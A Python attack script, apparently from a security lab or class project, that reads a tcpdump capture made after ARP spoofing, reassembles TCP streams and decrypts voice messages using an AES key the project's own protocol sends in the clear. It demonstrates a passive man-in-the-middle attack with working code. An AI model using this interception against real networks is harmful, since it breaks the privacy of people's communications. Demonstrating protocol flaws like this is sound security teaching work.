#!/usr/bin/env python3
"""
sniff_decode.py  --  the PASSIVE man-in-the-middle, done offline.

You are already in the middle (ARP spoof + ip_forward), so every byte of the
voice message crosses your network card. This script does NOT need the live
proxy or the iptables redirect to work -- it just reads a capture file that
tcpdump wrote, rebuilds the TCP conversation, and decrypts it with the AES key
that the sender foolishly put in the clear in the 57-byte header.

HOW TO USE
----------
1. While you are in the middle (bettercap running), capture the sender's
   traffic to a file:

       sudo tcpdump -i wlo1 -w /tmp/voice.pcap "tcp port 12347"

   Then have the sender send ONE message, and stop tcpdump with Ctrl-C.

2. Decode it:

       python3 sniff_decode.py /tmp/voice.pcap

   It writes the recovered audio to  captures/intercepted.wav  and prints the
   stolen key. That is the whole passive attack, proven end to end.

Only the Python standard library + the project's own crypto_core / protocol.
No scapy, no tshark needed.
"""

import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import crypto_core   # noqa: E402
import protocol      # noqa: E402

MAGIC = protocol.MAGIC          # b"VOIC"


# ---------------------------------------------------------------------------
# A tiny classic-pcap reader (the format `tcpdump -w` writes by default).
# ---------------------------------------------------------------------------
def read_pcap_packets(path):
    """Yield raw link-layer frames from a classic .pcap file."""
    with open(path, "rb") as f:
        gh = f.read(24)
        if len(gh) < 24:
            raise ValueError("file too short to be a pcap")
        magic = gh[:4]
        if magic in (b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
            endian = ">"          # big-endian
        elif magic in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"):
            endian = "<"          # little-endian (the usual case on x86)
        else:
            raise ValueError(
                "not a classic pcap file (got magic %r). If this is a pcapng "
                "file, re-capture with:  tcpdump -i wlo1 -w out.pcap ..." % magic
            )
        # global header: linktype is the last 4-byte field
        linktype = struct.unpack(endian + "I", gh[20:24])[0]
        while True:
            ph = f.read(16)
            if len(ph) < 16:
                return
            _ts_s, _ts_us, caplen, _origlen = struct.unpack(endian + "IIII", ph)
            data = f.read(caplen)
            if len(data) < caplen:
                return
            yield linktype, data


def parse_tcp(linktype, frame):
    """Return (src_ip, src_port, dst_ip, dst_port, seq, payload) or None."""
    # Strip the link-layer header to reach the IP packet.
    if linktype == 1:            # LINKTYPE_ETHERNET
        if len(frame) < 14:
            return None
        eth_type = struct.unpack("!H", frame[12:14])[0]
        offset = 14
        # hop over one 802.1Q VLAN tag if present
        if eth_type == 0x8100:
            eth_type = struct.unpack("!H", frame[16:18])[0]
            offset = 18
        if eth_type != 0x0800:   # not IPv4
            return None
        ip = frame[offset:]
    elif linktype == 101:        # LINKTYPE_RAW (raw IP)
        ip = frame
    elif linktype == 113:        # LINKTYPE_LINUX_SLL (cooked)
        if len(frame) < 16:
            return None
        if struct.unpack("!H", frame[14:16])[0] != 0x0800:
            return None
        ip = frame[16:]
    else:
        return None

    if len(ip) < 20 or (ip[0] >> 4) != 4:
        return None
    ihl = (ip[0] & 0x0F) * 4
    if ip[9] != 6:               # protocol 6 = TCP
        return None
    src_ip = ".".join(str(b) for b in ip[12:16])
    dst_ip = ".".join(str(b) for b in ip[16:20])
    total_len = struct.unpack("!H", ip[2:4])[0]
    ip = ip[:total_len] if total_len else ip   # trim ethernet padding

    tcp = ip[ihl:]
    if len(tcp) < 20:
        return None
    src_port, dst_port = struct.unpack("!HH", tcp[0:4])
    seq = struct.unpack("!I", tcp[4:8])[0]
    data_off = (tcp[12] >> 4) * 4
    payload = tcp[data_off:]
    return src_ip, src_port, dst_ip, dst_port, seq, payload


def reassemble(path, server_port=None):
    """Rebuild each one-directional TCP byte stream from the capture.

    Returns a dict {(src,sport,dst,dport): bytes} of reassembled payloads.
    """
    # segments[flow] = { absolute_seq: payload_bytes }
    segments = {}
    for linktype, frame in read_pcap_packets(path):
        parsed = parse_tcp(linktype, frame)
        if not parsed:
            continue
        src, sport, dst, dport, seq, payload = parsed
        if not payload:
            continue
        if server_port and server_port not in (sport, dport):
            continue
        flow = (src, sport, dst, dport)
        segments.setdefault(flow, {})[seq] = payload

    streams = {}
    for flow, segs in segments.items():
        base = min(segs)                      # first seq we saw for this flow
        out = bytearray()
        nxt = base
        # walk forward, tolerating retransmits / small gaps
        while nxt in segs:
            chunk = segs[nxt]
            out += chunk
            nxt += len(chunk)
        streams[flow] = bytes(out)
    return streams


def decode_stream(data):
    """Find a VOIC message anywhere in the byte stream and decrypt it."""
    idx = data.find(MAGIC)
    if idx < 0:
        return None
    msg = data[idx:]
    try:
        key, nonce, ciphertext, tag, cipher = protocol.unpack(msg)
    except ValueError as e:
        print(f"  [!] found VOIC header but could not unpack: {e}")
        return None
    plaintext = crypto_core.decrypt(key, nonce, ciphertext, tag, cipher)
    return key, plaintext


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)
    pcap = sys.argv[1]
    out_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "captures")
    os.makedirs(out_dir, exist_ok=True)

    print(f"[*] reading capture: {pcap}")
    streams = reassemble(pcap, server_port=12347)
    if not streams:
        print("[!] no TCP payload on port 12347 found in that capture.")
        print("    Re-capture with:  sudo tcpdump -i wlo1 -w /tmp/voice.pcap 'tcp port 12347'")
        sys.exit(2)

    found = 0
    for flow, data in streams.items():
        src, sport, dst, dport = flow
        result = decode_stream(data)
        if not result:
            continue
        key, plaintext = result
        found += 1
        out = os.path.join(out_dir, "intercepted.wav")
        with open(out, "wb") as f:
            f.write(plaintext)
        print()
        print(f"[+] INTERCEPTED a voice message  {src}:{sport} -> {dst}:{dport}")
        print(f"    stolen AES-256 key : {key.hex()}")
        print(f"    decrypted {len(plaintext)} bytes of audio")
        print(f"    saved -> {out}")

    if not found:
        print("[!] traffic was captured but no complete VOIC message was in it.")
        print("    Make sure the sender sent AFTER tcpdump started, and that the")
        print("    whole message was captured (stop tcpdump a second after sending).")
        sys.exit(3)
    print()
    print("[=] passive MITM complete: confidentiality broken using the in-clear key.")


if __name__ == "__main__":
    main()
